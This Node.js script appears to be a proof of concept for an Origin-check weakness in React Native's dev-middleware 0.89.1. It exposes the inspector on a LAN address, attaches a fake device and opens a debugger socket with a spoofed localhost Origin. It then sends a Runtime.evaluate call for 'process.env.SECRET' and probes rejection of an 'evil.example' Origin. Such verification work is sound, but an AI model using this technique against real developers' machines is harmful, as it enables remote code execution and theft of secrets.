import http from "node:http";
import { existsSync, readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { networkInterfaces } from "node:os";
import { join } from "node:path";

const packageDir = process.env.RN_DEV_MIDDLEWARE_PACKAGE_DIR;
if (!packageDir || !existsSync(join(packageDir, "package.json"))) {
  console.error(
    "Set RN_DEV_MIDDLEWARE_PACKAGE_DIR to an install of @react-native/dev-middleware@0.89.1",
  );
  process.exit(1);
}
const packageJson = JSON.parse(readFileSync(join(packageDir, "package.json"), "utf8"));
if (packageJson.version !== "0.89.1") {
  console.error(`Expected @react-native/dev-middleware@0.89.1, found ${packageJson.version}`);
  process.exit(1);
}

const require = createRequire(join(packageDir, "package.json"));
const WebSocket = require("ws");
const { createDevMiddleware } = require(join(packageDir, "dist/index.js"));
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = 18890;
const base = `http://${hostAddress}:${port}`;
const errors = [];
const { middleware, websocketEndpoints } = createDevMiddleware({
  serverBaseUrl: `http://localhost:${port}`,
  logger: {
    error: (...args) => errors.push(args.map(String).join(" ")),
    warn: (...args) => errors.push(args.map(String).join(" ")),
  },
  unstable_experiments: { enableStandaloneFuseboxShell: false },
});
const server = http.createServer((req, res) => {
  middleware(req, res, () => {
    res.writeHead(404);
    res.end("not found");
  });
});
server.on("upgrade", (req, socket, head) => {
  const pathname = new URL(req.url, "http://example.com").pathname;
  const endpoint = websocketEndpoints[pathname];
  if (!endpoint) {
    socket.destroy();
    return;
  }
  endpoint.handleUpgrade(req, socket, head, (ws) => endpoint.emit("connection", ws, req));
});

const waitForOpen = (socket) =>
  new Promise((resolve, reject) => {
    socket.once("open", resolve);
    socket.once("error", reject);
  });

const upgradeStatus = (url, headers) =>
  new Promise((resolve) => {
    const socket = new WebSocket(url, { headers });
    socket.on("unexpected-response", (_request, response) => resolve(response.statusCode));
    socket.on("open", () => {
      socket.close();
      resolve(101);
    });
    socket.on("error", () => resolve("ERROR"));
  });

const deviceEvents = [];
let device;
let debuggerSocket;
let serverAddress;
try {
  await new Promise((resolve) => server.listen(port, resolve));
  serverAddress = server.address();
  console.log(
    `listenerBind=${JSON.stringify({ address: serverAddress.address, family: serverAddress.family, port: serverAddress.port })}`,
  );
  console.log(`remoteBase=${base}`);

  device = new WebSocket(
    `ws://127.0.0.1:${port}/inspector/device?device=fakedev&name=Pixel&app=com.example.app`,
  );
  device.on("message", (data) => {
    const text = data.toString();
    deviceEvents.push(text);
    const message = JSON.parse(text);
    if (message.event === "getPages") {
      device.send(
        JSON.stringify({
          event: "getPages",
          payload: [
            {
              id: "page1",
              title: "Test RN App",
              app: "com.example.app",
              vm: "Hermes",
              capabilities: { nativePageReloads: true, supportsMultipleDebuggers: true },
            },
          ],
        }),
      );
      return;
    }
    if (message.event === "wrappedEvent") {
      const cdp = JSON.parse(message.payload.wrappedEvent);
      if (cdp.method === "Runtime.evaluate") {
        device.send(
          JSON.stringify({
            event: "wrappedEvent",
            payload: {
              pageId: message.payload.pageId,
              sessionId: message.payload.sessionId,
              wrappedEvent: JSON.stringify({
                id: cdp.id,
                result: { result: { type: "string", value: `EXECUTED:${cdp.params.expression}` } },
              }),
            },
          }),
        );
      }
    }
  });
  await waitForOpen(device);

  let jsonStatus = 0;
  let pages = [];
  const pageDeadline = Date.now() + 5000;
  while (Date.now() < pageDeadline && pages.length === 0) {
    const jsonResponse = await fetch(`${base}/json`);
    jsonStatus = jsonResponse.status;
    pages = await jsonResponse.json();
    if (pages.length === 0) await new Promise((resolve) => setTimeout(resolve, 100));
  }
  console.log(`jsonStatus=${jsonStatus}`);
  console.log(
    `jsonFirstPage=${JSON.stringify({
      id: pages[0]?.id,
      appId: pages[0]?.appId,
      deviceName: pages[0]?.deviceName,
      vm: pages[0]?.vm,
      webSocketDebuggerUrl: pages[0]?.webSocketDebuggerUrl,
    })}`,
  );

  const debugResponse = await new Promise((resolve, reject) => {
    debuggerSocket = new WebSocket(
      `ws://${hostAddress}:${port}/inspector/debug?device=fakedev&page=page1`,
      { headers: { Origin: `http://localhost:${port}` } },
    );
    const timer = setTimeout(() => reject(new Error("debugger response timeout")), 8000);
    debuggerSocket.on("open", () => {
      console.log(`spoofedOriginOpen=true`);
      debuggerSocket.send(
        JSON.stringify({
          id: 1,
          method: "Runtime.evaluate",
          params: { expression: "process.env.SECRET" },
        }),
      );
    });
    debuggerSocket.on("message", (data) => {
      clearTimeout(timer);
      debuggerSocket.close();
      resolve(data.toString());
    });
    debuggerSocket.on("error", (error) => {
      clearTimeout(timer);
      reject(error);
    });
  });
  console.log(`spoofedOriginResponse=${debugResponse}`);
  console.log(`deviceEvents=${JSON.stringify(deviceEvents)}`);

  console.log(
    `evilOriginStatus=${await upgradeStatus(
      `ws://${hostAddress}:${port}/inspector/debug?device=fakedev&page=page1`,
      { Origin: "http://evil.example" },
    )}`,
  );
  console.log(
    `noOriginStatus=${await upgradeStatus(
      `ws://${hostAddress}:${port}/inspector/debug?device=fakedev&page=page1`,
      {},
    )}`,
  );
  console.log(
    `serverOriginErrors=${JSON.stringify(
      errors.filter((line) => line.includes("Connection from DevTools failed to be established")),
    )}`,
  );
} finally {
  debuggerSocket?.close();
  device?.close();
  await new Promise((resolve) => server.close(resolve));
}
